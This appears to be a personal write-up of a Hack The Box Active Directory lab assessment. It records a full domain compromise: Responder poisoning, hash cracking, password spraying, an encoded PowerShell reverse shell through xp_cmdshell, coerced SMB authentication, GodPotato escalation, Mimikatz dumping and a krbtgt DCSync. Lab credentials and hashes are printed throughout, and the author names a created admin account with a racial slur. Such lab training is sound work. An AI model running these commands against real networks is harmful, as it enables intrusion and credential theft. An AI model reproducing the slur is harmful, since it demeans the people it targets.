---
"Type:": HTB_Section
tags:
  - AD
  - assessment
  - attack
  - htb
Links: "[[Skills assessment AD - Part 1]]"
---
---
# Introduction

> [!Instructions] Scenario
> Our client Inlanefreight has contracted us again to perform a full-scope internal penetration test. The client is looking to find and remediate as many flaws as possible before going through a merger & acquisition process. The new CISO is particularly worried about more nuanced AD security flaws that may have gone unnoticed during previous penetration tests. The client is not concerned about stealth/evasive tactics and has also provided us with a Parrot Linux VM within the internal network to get the best possible coverage of all angles of the network and the Active Directory environment.

### Targets / Scope:
```
10.129.129.26
```

Entry to the foothold:
```bash
ssh htb-student@10.129.120.100
```
`htb-student:HTB_@cademy_stdnt!`


> [!Question] Question 1
> ### Obtain a password hash for a domain user account that can be leveraged to gain a foothold in the domain. What is the account name?
> Answer: AB920

Let's begin enumerating the domain:
One inside the Foothold, enumerated the network interfaces:
```bash
ip a
(...)
 ens192: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether a2:de:ad:52:16:30 brd ff:ff:ff:ff:ff:ff
    altname enp11s0
    inet 10.129.120.100/16 brd 10.129.255.255 scope global dynamic noprefixroute ens192
       valid_lft 2147sec preferred_lft 2147sec
    inet6 dead:beef::1a2c:508f:7f06:9167/64 scope global dynamic noprefixroute 
       valid_lft 86401sec preferred_lft 14401sec
    inet6 fe80::66a4:d84b:1398:e8d/64 scope link noprefixroute 
       valid_lft forever preferred_lft forever
       
ens224: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether a2:de:ad:76:1f:75 brd ff:ff:ff:ff:ff:ff
    altname enp19s0
    inet 172.16.7.240/23 brd 172.16.7.255 scope global noprefixroute ens224
       valid_lft forever preferred_lft forever
    inet6 fe80::2957:2d31:5225:229a/64 scope link noprefixroute 
       valid_lft forever preferred_lft forever
```
We can see its inside the AD network with the range: 
`172.16.6.0/23` 
We cat the `/etc/hosts` file to find possible domains:
```bash
cat /etc/hosts
(...)
172.16.7.3 inlanefreight.local dc01
```
Found the DC. 
Now lets enumerate the DC and try to find any other hosts in the network:

```bash
sudo nmap -sV -sC -A -p- -v -Pn 172.16.7.3

Nmap scan report for inlanefreight.local (172.16.7.3)                                                                              
Host is up (0.0018s latency).                                                                                                      
Not shown: 65511 closed tcp ports (reset)                                                                                          
PORT      STATE SERVICE       VERSION                                                                                              
53/tcp    open  domain        Simple DNS Plus                                                                                      
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-07-23 14:41:21Z)                                       
135/tcp   open  msrpc         Microsoft Windows RPC                                                                                
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn                                                                        
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: INLANEFREIGHT.LOCAL0., Site: Default-First-Site-Name
)                                                                                                                                  
445/tcp   open  microsoft-ds?                                                                                                      
464/tcp   open  kpasswd5?                                                                                                          
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0                                                                  
636/tcp   open  tcpwrapped                                                                                                         
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: INLANEFREIGHT.LOCAL0., Site: Default-First-Site-Name
)                                                                                                                                  
3269/tcp  open  tcpwrapped                                                                                                         
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)                                                              
|_http-server-header: Microsoft-HTTPAPI/2.0                                                                                        
|_http-title: Not Found                                                                                                            
9389/tcp  open  mc-nmf        .NET Message Framing                                                                                 
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)                                                              
|_http-server-header: Microsoft-HTTPAPI/2.0 
```
This is very clearly the DC, and we can see it has AD LDAP enabled not to mention DNS, and many others we can enumerate further.

We will now move on to listening to the network using responder, and possibly capturing or intercepting unencrypted data.

After attaching Responder to the network interface, we saw that there is LLMNR present in the AD network:
```bash
sudo responder -I ens224 -A

[+] Listening for events...

[Analyze mode: MDNS] Request by 172.16.7.3 for INLANEFRIGHT.LOCAL, ignoring
[Analyze mode: LLMNR] Request by 172.16.7.3 for INLANEFRIGHT, ignoring
[Analyze mode: LLMNR] Request by 172.16.7.3 for INLANEFRIGHT, ignoring
```

From here my only logical course of action is to maybe see if we can intercept or spoof LLMNR or MDNS requests, starting responder not in passive mode:
```bash
sudo responder -I ens224 -A

[+] Listening for events...

[*] [MDNS] Poisoned answer sent to 172.16.7.3      for name INLANEFRIGHT.LOCAL
[*] [LLMNR]  Poisoned answer sent to 172.16.7.3 for name INLANEFRIGHT
```
Here is the captured, `SMB-NTLMv2-SSP`:
```
AB920::INLANEFREIGHT:77bd3c16c4149dbc:7B9CC619BDA5E73BBD7DEA40AFF23FC4:010100000000000000872DB6911ADD0121B482205F7E6B730000000002000800480052003300330001001E00570049004E002D0048004100480054004F0037005400340045004600310004003400570049004E002D0048004100480054004F003700540034004500460031002E0048005200330033002E004C004F00430041004C000300140048005200330033002E004C004F00430041004C000500140048005200330033002E004C004F00430041004C000700080000872DB6911ADD01060004000200000008003000300000000000000000000000002000002AB5C2023CD3E7563C2488D41011CB0976E3FD81EBFFB5D1C562019BC68981BE0A0010000000000000000000000000000000000009002E0063006900660073002F0049004E004C0041004E0045004600520049004700480054002E004C004F00430041004C00000000000000000000000000
```
Answering question 1, next question:

> [!question] Question 2
> ### What is This user's cleartext password?
> **Answer:** weasal 

From here we can assume that we are tasked with cracking this password offline, possibly using a commonly used cracking list called `rockyou.txt` in these assessments.
Hashcat was used with the following optimizations for my NVDIA gpu:
```
.\hashcat.exe -m 5600 .\hashy.txt ..\..\wordlists\rockyou.txt -d 1 -w 3 -O
```
Answering question 2.
Now that we have successfuly managed to obtain a foothold inside the network by compromising account: `AB920:weasal`, we are tasked with the following.

> [!question] Question 2
> ### Submit the contents of the C:\flag.txt file on MS01
> `aud1t_gr0up_m3mbersh1ps!`

With this in mind, we have not yet gotten the IP of any other hosts in the network, other than the DC, which is why I think listening passively using `wireshark` or `tcpdump` to the network, I can find other hosts on the network.

```bash
sudo -E wireshark  
```
From there we managed to see some ARP requests passively which pointed to another host we can scan in the network, possibly the MS01 we are looking for.
![[AD_wireshark_01.png]]
`172.16.7.60` lets scan it:
```bash
sudo nmap -sV -sC -A -p- -v -Pn 172.16.7.60

PORT      STATE SERVICE       VERSION                                                         
135/tcp   open  msrpc         Microsoft Windows RPC                                           
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn                                   
445/tcp   open  microsoft-ds?                                                                 
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM                    
| ms-sql-ntlm-info:                                                                           
|   Target_Name: INLANEFREIGHT                                                                
|   NetBIOS_Domain_Name: INLANEFREIGHT                                                        
|   NetBIOS_Computer_Name: SQL01                                                              
|   DNS_Domain_Name: INLANEFREIGHT.LOCAL                                                      
|   DNS_Computer_Name: SQL01.INLANEFREIGHT.LOCAL                                              
|   DNS_Tree_Name: INLANEFREIGHT.LOCAL
```
We ended up finding the SQL server, lets keep looking for the other host.
![[AD_wireshark_02.webp|468]]
Next nmap:
```bash
sudo nmap -sV -sC -A -p- -v -Pn 172.16.7.50

PORT      STATE SERVICE       VERSION                                                         
135/tcp   open  msrpc         Microsoft Windows RPC                                           
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn                                   
445/tcp   open  microsoft-ds?                                                                 
3389/tcp  open  ms-wbt-server Microsoft Terminal Services                                     
| ssl-cert: Subject: commonName=MS01.INLANEFREIGHT.LOCAL                                      
| Issuer: commonName=MS01.INLANEFREIGHT.LOCAL
```

Now we can attempt to RDP or WinRM into the target host, MS01:
```
xfreerdp3 /v:172.16.7.50 /u:AB920 /p:'weasal'
```

Successfully logged inside, now retrieving the loot.
`aud1t_gr0up_m3mbersh1ps!`

> [!question] Question 3
> ### Use a common method to obtain weak credentials for another user. Submit the username for the user whose credentials you obtain.
> `BR086`

There are many ways we could go about this, if we are talking specifically about weak credentials I can enumerate the domain for users with weak credentials.
First lets inspect what tools are available for AD enumeration in MS01, or if the need to import exists, or if we will leverage only Linux based enumeration tools.
MS01 does not seem to have AD suite of tools.

We will also enumerate which groups our current foothold is part of:
```powershell
net user AB920 /domain
(...)
Global Group memberships     *Domain Users
```
Seems like a very unprivileged user, only part of the Domain Users group.

Now for the part of actually finding a user with weak passwords, the things that come to mind are:
* Enumerating users with cleartext passwords in comments, or objects
* Enumerating for `PASSWD_NOTREQ` field in the users settings
* Kerberoasting
* GPP cleartexts
* Scripts with cleartexts
* ASEPRoasting
* Password Spraying

Enumerated the comments users have, found no cleartext passwords:
```bash
ldapsearch -x -H ldap://172.16.7.3 -D 'AB920@inlanefreight.local' -w 'weasal' -b "DC=inlanefreight,DC=local" "(&(objectCategory=person)(objectClass=user)(description=*))" sAMAccountName description
```

Enumerated users with `PASSWD_NOTREQ`:
```bash
ldapsearch -x -H ldap://172.16.7.3 -D 'AB920@inlanefreight.local' -w 'weasal' -b "DC=inlanefreight,DC=local" "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=32))" sAMAccountName userAccountControl
```
Only `guest` account had that enabled like normally, which wouldn't elevate our privileges.
Now lets enumerate SPNs:
```bash
GetUserSPNs.py -dc-ip 172.16.7.3 INLANEFREIGHT.LOCAL/AB920


Password:
No entries found!
```
Im not sure if this user simply does not have the privileges to kerberoast or if actually there isn't any SPNs.

I will enumerate for GPP cleartexts:
```bash
crackmapexec smb 172.16.7.3 -u AB920 -p weasal -M gpp_autologin
```
```
crackmapexec smb 172.16.7.3 -u AB920 -p weasal -M gpp_password
```
No cleartext GPP credentials. 

Let's create a list with all valid usernames:
```bash
sudo crackmapexec ldap 172.16.7.3 -u 'AB920' -p 'weasal' --users > output.txt
```
```bash
awk '{print $5}' output.txt | grep -vE "(Windows|LOCAL\\\\AB920|^$)" > valid_ad_users
```
Make sure to also remove the color from CME.
```bash
cat valid_ad_users | sed 's/\x1b\[[0-9;]*m//g' > users.txt
```
To enumerate for users that have Kerberos Pre-Authentication turned off: 
```bash
GetNPUsers.py inlanefreight.local/AB920:weasal -dc-ip 172.16.7.3 -usersfile valid_ad_users -outputfile asrep.hashes
```
no valid returns.

Time to Spray some passwords, lets try a simple password to spray: `Welcome1`
```bash
kerbrute passwordspray -d inlanefreight.local --dc 172.16.7.3 valid_domain_users Welcome1
```
```bash
for u in $(cat valid_domain_users); do rpcclient -U "$u%Welcome1" -c "getusername;quit" 172.16.5.5 | grep Authority; done
```

This didn't seem to work, I will enumerate further things like group memberships with Bloodhound.
```
sudo bloodhound-python -u 'AB920' -p 'weasal' -ns 172.16.7.5 -d inlanefreight.local -c all
```
After loading everything into bloodhound, I realized the issue, there are actually 2900 users in this AD environment, but the reality is, when we requested them from `crackmapexec`, it has a LDAP query limit of 1000 users, which is why we were getting nothing back. 
We will opt for `ldapsearch` that knows how to page the results:
```bash
ldapsearch -h 172.16.7.3 -D 'AB920@inlanefreight.local' -w 'weasal' -b "DC=inlanefreight,DC=local" -E pr=1000/noprompt "(objectClass=user)" sAMAccountName | grep "sAMAccountName:" > output.txt
```
```bash
awk '/sAMAccountName:/ && !/\$$/ {print $2}' output.txt > users.txt
```

Spray:
```bash
kerbrute passwordspray -d inlanefreight.local --dc 172.16.7.3 users.txt Welcome1

    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: dev (9cfb81e) - 07/27/26 - Ronnie Flathers @ropnop

2026/07/27 02:46:55 >  Using KDC(s):
2026/07/27 02:46:55 >  	172.16.7.3:88

2026/07/27 02:47:12 >  [+] VALID LOGIN:	 BR086@inlanefreight.local:Welcome1
```
> [!question] Question 5
> ### What is this user's password?
> `Welcome1`
> 

Nice we got `BR086:Welcome1` lets see who is this and what is it part of:
Group Domain Users, and IT Managers. Lets see what we can access with it. Seems like it cant log on to the DC or Any computer for that matter, only access to SMB. 

> [!question] Question 6
> ### Locate a configuration file containing an MSSQL connection string. What is the password for the user listed in this file?
> `D@ta_bAse_adm1n!`

Lets enumerate SMB shares.
```bash
sudo crackmapexec smb 172.16.7.60 -u 'BR086' -p 'Welcome1' --shares

SMB         172.16.7.60     445    SQL01            [+] Enumerated shares
SMB         172.16.7.60     445    SQL01            Share           Permissions     Remark
SMB         172.16.7.60     445    SQL01            -----           -----------     ------
SMB         172.16.7.60     445    SQL01            ADMIN$                          Remote Admin
SMB         172.16.7.60     445    SQL01            C$                              Default share
SMB         172.16.7.60     445    SQL01            IPC$            READ            Remote IPC
```
```bash
 [+] Enumerated shares
SMB         172.16.7.3      445    DC01             Share           Permissions     Remark
SMB         172.16.7.3      445    DC01             -----           -----------     ------
SMB         172.16.7.3      445    DC01             ADMIN$                          Remote Admin
SMB         172.16.7.3      445    DC01             C$                              Default share
SMB         172.16.7.3      445    DC01             Department Shares READ            Share for department users
SMB         172.16.7.3      445    DC01             IPC$            READ            Remote IPC
SMB         172.16.7.3      445    DC01             NETLOGON        READ            Logon server share 
SMB         172.16.7.3      445    DC01             SYSVOL          READ            Logon server share
```
In my eyes the interesting ones worth enumerating for scripts or information is the IPC of SQL01, and the SYSVOL, and Department Shares of the DC.
```bash
smbclient '//172.16.7.3/Department Shares' -U BR086%Welcome1
```

Browsing the SMB shares I could only find one setup file called `web.conf` I connected using SMBCLIENT, and downloaded it. Inside of this file there was a hardcoded password.
```html
 </masterDataServices>  
       <connectionStrings>
           <add name="ConString" connectionString="Environment.GetEnvironmentVar
iable("computername")+'\SQLEXPRESS';Initial Catalog=Northwind;User ID=netdb;Pass
word=D@ta_bAse_adm1n!"/>
       </connectionStrings>
  </system.web>
```

Now we have managed to gain access to a user of the MSSQL server seems like: `netdb:D@ta_bAse_adm1n!`
> [!question] Question 7
> ### Submit the contents of the flag.txt file on the Administrator Desktop on the SQL01 host.
> `s3imp3rs0nate_cl@ssic`

Lets try to authenticate to the MSSQL server:
```
mssqlclient.py -p 1433 netdb:'D@ta_bAse_adm1n!'@172.16.7.60
```

Lets leverage this for command execution.
Once inside make sure that command execution `xp_cmdshell` is enabled.
```bash
xp_cmdshell whoami

nt service\mssql$sqlexpress
```
Reverse shell
```powershell
xp_cmdshell powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACA <base64>
```
After getting the shell:
```powershell
PS C:\> whoami /priv 

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

Seems like I landed and I dont have that much privileges, lets try to get the SQLSVC accounts hash, by authenticating to a malicious smb server:
```bash
sudo impacket-smbserver share ./ -smb2support
```
```sql
EXEC master..xp_dirtree '\\172.16.7.240\share\'
```
In the end I realized that AD computer accounts with a $ in the beginning of their hash are 120 character uncrackable hashes.

I extracted the hash of the sysadmin in MSSQL:
```
SELECT name, password_hash FROM sys.sql_logins WHERE name = 'sa';
```
```
0x020041d086dec71bbe515830f5cd147a6ea00c9f7b104642e10d6bb30d8b9c4f1abb5c118aedabfe3fd84b3a97445b9f2737c7491f48e51558061645d3a5228ee2e01c3b94be
```

Since we have `SeImpersonatePrivilege        Impersonate a client` perms it means we can escalate out privileges. 
There is a tool called `GodPotato` that automatically does this for us:
```powershell
.\pot.exe -cmd "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUA(base64)"
```
After getting the shell back:
```powershell
whoami
nt authority\system
```
Flag: `s3imp3rs0nate_cl@ssic`

> [!question] Question 7
> ### Submit the contents of the flag.txt file on the Administrator Desktop on the SQL01 host.
> `s3imp3rs0nate_cl@ssic`

Created a user for easier access via RDP:
```powershell
net user nigger Welcome1 /add
net localgroup Administrators nigger /add
net localgroup "Remote Desktop Users" nigger /add
```
Now that we RDP inside lets extract everything with Mimikatz file transfer it until the RDP sesh.
```
sekurlsa::logonpasswords
```
Inside found `mssqlsvc` password:
```
 * Username : mssqlsvc                                                                                                   * Domain   : INLANEFREIGHT.LOCAL                                                                                        * Password : Sup3rS3cur3maY5ql$3rverE
```
`mssqlsvc:Sup3rS3cur3maY5ql$3rverE`

We now have obtained a service account. next question:
> [!question] Question 8
>### Submit the contents of the flag.txt file on the Administrator Desktop on the MS01 host.
>`exc3ss1ve_adm1n_r1ights!`

We can start by authenticating as `mssqlsvc`:
```bash
xfreerdp /v:172.16.7.50 /u:mssqlsvc /p:'Sup3rS3cur3maY5ql$3rverE'
```
It seems like `mssqlsvc` has local admin.
> [!question] Question 9
>### Obtain credentials for a user who has GenericAll rights over the Domain Admins group. What's this user's account name?
>`CT059`

We will ask AI to generate a cypher query for us to locate a user with Generic All over Domain Admins:
```
MATCH p=(u:User)-[:GenericAll]->(g:Group) 
WHERE g.name =~ "(?i)DOMAIN ADMINS@INLANEFREIGHT.LOCAL" 
RETURN p
```
![[AD_bloodhound_screenshot.webp]]

I will now import mimikatz also to `MS01` to see if maybe there I can find the hash of this user, or another user in this machine that has DCSync rights.
Nothing interesting found.
Tried to RDP into DC with mssqlsvc, lets try winRM.
```bash
evil-winrm -i 172.16.7.3 -u mssqlsvc -p 'Sup3rS3cur3maY5ql$3rverE'
```
> [!question] Question 10
>### Crack this user's password hash and submit the cleartext password as your answer.
>`charlie1`

the only ideas I currently have to somehow get the hash of `CT059` since we do not have any user that possesses DCSync is probably the following:
* LLMNR - MDNS spoofing from Local admin
* Corercing authentication via, Petitpotam, or PrintSpooler.

Lets try to upload Inveigh to MS01.
Usage:
```powershell
.\Inveigh.exe
```
AMAZING, it outputted CT059s NTLMV2:
```
CT059::INLANEFREIGHT:2A374949C4E9FF1D:C7ED12324A31468EAFFF8037EEF05C6F:0101000000000000C61B9763EE1DDD01769451C39BCE72A50000000002001A0049004E004C0041004E0045004600520045004900470048005400010008004D005300300031000400260049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C00030030004D005300300031002E0049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C000500260049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C0007000800C61B9763EE1DDD01060004000200000008003000300000000000000000000000002000006B1BEAB68B8C9C986A95368FCCC9B692F67E1FE77A0BC2F7D084A510F324E9F80A001000000000000000000000000000000000000900200063006900660073002F003100370032002E00310036002E0037002E0035003000000000000000000000000000
```
Cracking offline with hashcat, `Rockyou.txt` mode 5600, got `charlie1`.
`CT059:charlie1`
THIS USER CAN RDP INTO THE DC. 
Since this user has generic All access to Domain Admins, I will proceed to add myself to Domain Admins or create a new user.
Because the DC does not have any AD management tools installed we will need to do it manually: 
```powershell
$Group = [ADSI]"LDAP://CN=Domain Admins,CN=Users,DC=inlanefreight,DC=local"

$Group.Add("LDAP://CN=CT059,CN=Users,DC=inlanefreight,DC=local")
```
To verify we have been added as a domain admin:
```powershell
([ADSI]"LDAP://CN=Domain Admins,CN=Users,DC=inlanefreight,DC=local").member
```
AND FINALLY, execute a runas to elevate the privileges:
```powershell
runas /user:inlanefreight\CT059 powershell
```
After that to run as administrator locally:
```powershell
Start-Process powershell -Verb RunAs
```

>[!success] Flag
> `acLs_f0r_th3_w1n!`

And for the NTLM hash of `KRBTGT` lets dcsync from mimikatz:
```
lsadump::dcsync /domain:INLANEFREIGHT.LOCAL /user:INLANEFREIGHT\krbtgt
```
`7eba70412d81c1cd030d72a3e8dbe05f`